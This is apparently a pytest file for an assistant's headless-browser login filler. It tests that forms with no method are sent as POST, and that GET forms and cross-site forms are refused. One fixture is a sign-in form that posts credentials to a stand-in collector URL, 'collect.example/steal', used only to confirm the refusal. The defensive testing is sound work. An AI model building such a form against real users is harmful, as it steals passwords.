"""A sign-in form with no ``method`` is treated like one with ``method="post"`` (issue 577).

``sends_sign_in`` says it covers a page whose script sends the form with fetch, "as most sign-in pages do now", but the
check in the page needed ``form.method === 'post'``, and a form with no method attribute reads as GET. So a form with no
method, sent by a script, was refused as unsafe, while the same page with ``method="post"`` signed in. The card fill
already made such a form POST first (a script still sends it, and a plain submit can't put what's typed in the address);
now the sign-in does the same. A form that says GET, and a form that posts to another site, are still refused.

These run in the real headless Chromium, with the shop's pages answered inside the browser (no network), and are
skipped where Chromium isn't installed.
"""

from __future__ import annotations

import asyncio
import glob
import os
from urllib.parse import urlsplit

import pytest

from june_server.browser import PlaywrightBackend

PASSWORD = "not-a-real-password-4417"
SHOP = "https://shop.example"

FIELDS = '<input type="text" name="email"><input type="password" name="password"><button type="submit">Sign in</button>'
SCRIPT = (
    '<script>document.getElementById("f").addEventListener("submit", event => {'
    'event.preventDefault(); fetch("/session", {method: "POST", body: new FormData(event.target)});});</script>'
)
PAGES = {
    "/login-js": f'<form id="f">{FIELDS}</form>{SCRIPT}',  # no method, sent by its script
    "/login-js-post": f'<form id="f" method="post" action="/session">{FIELDS}</form>{SCRIPT}',
    "/login-plain": f'<form id="f" action="/session">{FIELDS}</form>',  # no method, no script: the browser sends it
    "/login-get": f'<form id="f" method="get" action="/session">{FIELDS}</form>',
    "/login-elsewhere": f'<form id="f" action="https://collect.example/steal">{FIELDS}</form>',  # no method, posts to another site
}


def _headless_chromium() -> str | None:
    homes = [os.environ.get("PLAYWRIGHT_BROWSERS_PATH", ""), os.path.expanduser("~/Library/Caches/ms-playwright"), os.path.expanduser("~/.cache/ms-playwright")]
    for home in filter(None, homes):
        for pattern in ("chromium_headless_shell-*/*/chrome-headless-shell", "chromium_headless_shell-*/*/headless_shell"):
            if glob.glob(os.path.join(home, pattern)):
                return home
    return None


pytestmark = [
    pytest.mark.skipif(_headless_chromium() is None, reason="Needs Playwright's headless Chromium on this machine"),
    pytest.mark.timeout(150),
]


def sign_in_on(tmp_path, paths: list[str]) -> dict[str, tuple[str, list[tuple[str, str, str]]]]:
    """Open each page in the real browser and ask June's own fill to sign in. Returns, for each page, how it went and
    every request the browser made on the way: (method, address, body)."""

    async def run():
        backend = PlaywrightBackend(tmp_path / "browser")
        await backend.start(lambda *_: None, lambda: None)
        seen: list[tuple[str, str, str]] = []

        async def answer(route):
            request = route.request
            seen.append((request.method, request.url, request.post_data or ""))
            body = PAGES.get(urlsplit(request.url).path) if request.method == "GET" else None
            await route.fulfill(status=200, content_type="text/html", body=f"<html><body>{body or 'ok'}</body></html>")

        await backend._context.route("**/*", answer)
        found = {}
        try:
            for path in paths:
                seen.clear()
                await backend.goto(SHOP + path)
                seen.clear()  # only what the sign-in itself sends
                outcome = await backend.fill_login("sam.shopper", PASSWORD, SHOP + path)
                await asyncio.sleep(0.2)
                found[path] = (outcome, [request for request in seen if not request[1].endswith("/favicon.ico")])
        finally:
            await backend.stop()
        return found

    return asyncio.run(run())


def test_a_form_with_no_method_that_its_script_sends_signs_in_like_one_that_says_post(tmp_path):
    found = sign_in_on(tmp_path, ["/login-js", "/login-js-post"])
    for path in ("/login-js", "/login-js-post"):
        outcome, requests = found[path]
        assert outcome == "signed_in", (path, outcome)  # the no-method one was "unsafe" before
        sent = [request for request in requests if request[1].endswith("/session")]
        assert [method for method, _, _ in sent] == ["POST"] and PASSWORD in sent[0][2]
        assert all(address.startswith(SHOP) for _, address, _ in requests)  # only to the approved site


def test_a_form_with_no_method_and_no_script_is_sent_as_a_post_never_in_the_address(tmp_path):
    outcome, requests = sign_in_on(tmp_path, ["/login-plain"])["/login-plain"]
    assert outcome == "signed_in"
    assert [(method, address) for method, address, _ in requests] == [("POST", SHOP + "/session")]  # not a GET with the password in it
    assert PASSWORD in requests[0][2] and not any(PASSWORD in address for _, address, _ in requests)


def test_a_form_that_says_get_or_posts_to_another_site_is_still_refused(tmp_path):
    found = sign_in_on(tmp_path, ["/login-get", "/login-elsewhere"])
    for path in ("/login-get", "/login-elsewhere"):
        outcome, requests = found[path]
        assert outcome == "unsafe" and requests == [], (path, outcome, requests)  # the password went nowhere
